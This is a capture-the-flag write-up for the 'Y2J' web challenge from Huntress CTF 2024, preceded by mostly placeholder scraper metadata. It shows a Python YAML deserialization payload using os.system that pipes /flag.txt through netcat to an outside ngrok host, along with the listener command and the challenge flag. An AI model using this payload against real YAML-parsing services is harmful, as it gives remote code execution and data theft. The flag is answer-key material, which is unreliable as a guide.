---
title: "readme"
contest: "Huntress CTF 2024"
year: "2024"
difficulty: "medium"
vuln_type: "web_deser"
attack_chain: "!!python3 → nc -lnvp 1337"
key_payload: "flag{b20870a1955ac22377045e3b2dcb832a}"
one_liner: "readme"
lesson: "|"
quality: "medium"
full_path: "Huntress CTF 2024-readme.full.md"
meta_path: "Huntress CTF 2024-readme.meta.md"
images_removed: true
images_removed_count: 1
schema_version: "v3.1.0-GitHub-Import"
summary: "readme"
category: "misc"
time_required: "medium"
difficulty_score: 3
code_blocks_count: 5
images_count: 1
last_verified: "2026-09-24"
contest_type: "open"
wp_url: "https://github.com/sp34rh34d/CTF-writeups/blob/main/Huntress CTF 2024/Y2J/readme.md"
wp_author: "sp34rh34d"
reasoning_chain:
  - "触发点: GitHub 仓库批量入库（sp34rh34d-CTF-writeups）"
  - "假设: 内容真实（来自 GitHub 公开仓库，未审计）"
  - "动作: 启发式提取 frontmatter + 5 段占位推理链"
  - "观察: P1-D 可用 LLM 重抽 reasoning_chain 提升质量"
  - "下一步: 后续用 LLM 提取完整 5 段推理链 / 工具 / 失败尝试"
failed_attempts:
  - "未尝试 (占位 - 待 GitHub 原始 WP 补充)"
key_observations:
  - "仓库结构清晰: sp34rh34d-CTF-writeups"
  - "内容来源: GitHub 公开 writeup 集合"
  - "可能与已有 WP 重复（同名不同比赛）"
prerequisites:
  - "对应比赛方向的基础知识"
  - "对应工具的基本使用"
---

# readme

## Name: Y2J
#### Author: @JohnHammond#6971
#### Category: Web
#### Difficulty: N/D
#### Description: Everyone was so worried about Y2K, but apparently it was a typo all along!!

The real world-ending fears were from Y2J!

Find the flag.txt file in the root of the filesystem.

## Procedure
The website convert Yaml file to Json, so this mean our vulnerability is about Yaml Deserialization, we can find some payloads at [hacktricks](https://book.hacktricks.xyz/pentesting-web/deserialization/python-yaml-deserialization)

After send the payload ```!!python3``` we can confirm the Yaml Deserialization vulnerability

<img width="1200" alt="Screenshot 2024-11-03 at 5 18 41 PM" src="https://github.com/user-attachments/assets/ac7f4824-57ff-442e-8868-3b3b64623645">


Open a new shell console ```nc -lnvp 1337``` and using ngrok ```./ngrok tcp 1337```, we send the following payload 

```
!!python/object/apply:os.system
args: ["cat /flag.txt |nc 2.tcp.ngrok.io 11855"]
```

then check our nc listening at 1337, and we can see our flag.

![Screenshot 2024-10-25 at 11 34 22 AM](https://github.com/user-attachments/assets/9752b547-e046-4b61-8221-c84ab3d422b3)


flag ```flag{b20870a1955ac22377045e3b2dcb832a}```
